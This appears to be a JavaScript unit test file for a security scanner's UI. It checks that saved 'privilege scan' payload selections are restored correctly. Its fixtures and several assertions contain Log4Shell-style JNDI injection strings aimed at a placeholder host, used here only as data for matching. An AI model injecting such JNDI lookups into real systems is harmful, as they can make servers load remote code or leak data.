/**
 * 特权扫描策略回显映射单测（回归 2026-09-12「保存的特权扫描策略重启后全部未选中」）
 */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { restoreStrategySelection } from '../src/components/js/utils/privilegeStrategy.ts';

const OPTIONS = [
  { name: 'A', payload: '${jndi:ldap://TestSecScan/index}' },
  { name: 'B', payload: '${jndi:dns://TestSecScan}' },
  { name: 'C', payload: 'http://TestSecScan' },
];

test('保存过的内置 Payload 应恢复勾选', () => {
  const r = restoreStrategySelection(
    ['${jndi:ldap://TestSecScan/index}', '${jndi:dns://TestSecScan}'],
    OPTIONS
  );
  assert.deepEqual(r.strategies, [true, true, false]);
});

test('空 Payloads 全部未勾选，且保留当前自定义内容', () => {
  const r = restoreStrategySelection([], OPTIONS, 'my-custom');
  assert.deepEqual(r.strategies, [false, false, false]);
  assert.equal(r.customPayload, 'my-custom');
});

test('undefined Payloads 安全返回全未勾选', () => {
  const r = restoreStrategySelection(undefined, OPTIONS, 'keep');
  assert.deepEqual(r.strategies, [false, false, false]);
  assert.equal(r.customPayload, 'keep');
});

test('未命中内置的 Payload 归入自定义（按行）', () => {
  const r = restoreStrategySelection(
    ['${jndi:ldap://TestSecScan/index}', '${custom:one}', '${custom:two}'],
    OPTIONS
  );
  assert.deepEqual(r.strategies, [true, false, false]);
  assert.equal(r.customPayload, '${custom:one}\n${custom:two}');
});

test('全部命中内置时不覆盖自定义（避免清空用户输入）', () => {
  const r = restoreStrategySelection(['${jndi:dns://TestSecScan}'], OPTIONS, 'keep-me');
  assert.deepEqual(r.strategies, [false, true, false]);
  assert.equal(r.customPayload, 'keep-me');
});
